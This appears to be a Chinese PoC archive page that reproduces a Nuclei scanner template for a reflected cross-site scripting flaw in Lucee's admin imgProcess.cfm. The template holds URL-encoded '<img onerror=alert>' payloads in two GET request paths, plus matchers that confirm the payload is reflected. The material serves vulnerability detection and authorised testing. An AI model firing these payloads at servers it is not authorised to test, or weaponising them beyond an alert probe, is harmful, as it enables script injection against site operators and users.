---
title: 'lucee-xss: Lucee - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: ''
product: lucee
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/lucee-xss.yaml
biupoc_url: https://poc.biu.life/ti/8JzVthmyjWhOEBmjzAmFJu94Jwje2vy6MNFcPpfIq4m_TmUf1Kh0LgewvCHLg5FHPJBbLDYKPocpQFce
references:
- https://security.snyk.io/vuln/SNYK-JAVA-ORGLUCEE-14427044
- https://www.exploit-db.com/exploits/51668
- https://www.vulncheck.com/advisories/lucee-authenticated-reflected-cross-site-scripting-via-admin-interfaces
- https://github.com/advisories/GHSA-fj37-48wv-9r2p
- https://nvd.nist.gov/vuln/detail/CVE-2023-53880
- https://dev.lucee.org/t/sanitize-all-submitted-forms-by-default-xss/10277
- https://www.bennadel.com/blog/4071-using-the-owasp-java-html-sanitizer-in-lucee-cfml-5-3-7-48-to-sanitize-html-input-and-prevent-xss-attacks.htm
- https://docs.lucee.org/categories/html.html
- https://www.openbugbounty.org/reports/972388/
- https://cve.imfht.com/detail/CVE-2023-53880?lang=en
---

# lucee-xss: Lucee - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/8JzVthmyjWhOEBmjzAmFJu94Jwje2vy6MNFcPpfIq4m_TmUf1Kh0LgewvCHLg5FHPJBbLDYKPocpQFce) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：lucee
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Lucee contains a cross-site scripting vulnerability. It allows remote attackers to inject arbitrary JavaScript into the responses returned by the server.

## PoC

```yaml
id: lucee-xss

info:
  name: Lucee - Cross-Site Scripting
  author: incogbyte
  severity: high
  description: Lucee contains a cross-site scripting vulnerability. It allows remote attackers to inject arbitrary JavaScript into the responses returned by the server.
  reference:
    - https://www.acunetix.com/vulnerabilities/web/lucee-server-arbitrary-file-creation/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-79,CWE-83
  metadata:
    max-request: 2
  tags: lucee,xss,unauth,intrusive,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/lucees3ezf%3cimg%20src%3da%20onerror%3dalert('{{randstr}}')%3elujb7/admin/imgProcess.cfm"
      - "{{BaseURL}}/lucee/lucees3ezf%3cimg%20src%3da%20onerror%3dalert('{{randstr}}')%3elujb7/admin/imgProcess.cfm"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "<img src=a onerror=alert('{{randstr}}')>"
          - "MissingIncludeException"
          - "lucee-err"
        part: body
        condition: and
# digest: 4b0a00483046022100d4e211b7ce7b83dd24d8c14b7f96c3b747f829e058b6bd8e8cc0d86d52ef4c5b022100f28f850d3d5000214288a600558d2532229174b02d4cd75132f6eb8e92c01142:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_lucee-xss-lucee-cross-site-scripting.yaml`](../../pocs/2025/2025_lucee-xss-lucee-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/lucee-xss.yaml
- https://security.snyk.io/vuln/SNYK-JAVA-ORGLUCEE-14427044
- https://www.exploit-db.com/exploits/51668
- https://www.vulncheck.com/advisories/lucee-authenticated-reflected-cross-site-scripting-via-admin-interfaces
- https://github.com/advisories/GHSA-fj37-48wv-9r2p
- https://nvd.nist.gov/vuln/detail/CVE-2023-53880
- https://dev.lucee.org/t/sanitize-all-submitted-forms-by-default-xss/10277
- https://www.bennadel.com/blog/4071-using-the-owasp-java-html-sanitizer-in-lucee-cfml-5-3-7-48-to-sanitize-html-input-and-prevent-xss-attacks.htm
- https://docs.lucee.org/categories/html.html
- https://www.openbugbounty.org/reports/972388/
- https://cve.imfht.com/detail/CVE-2023-53880?lang=en
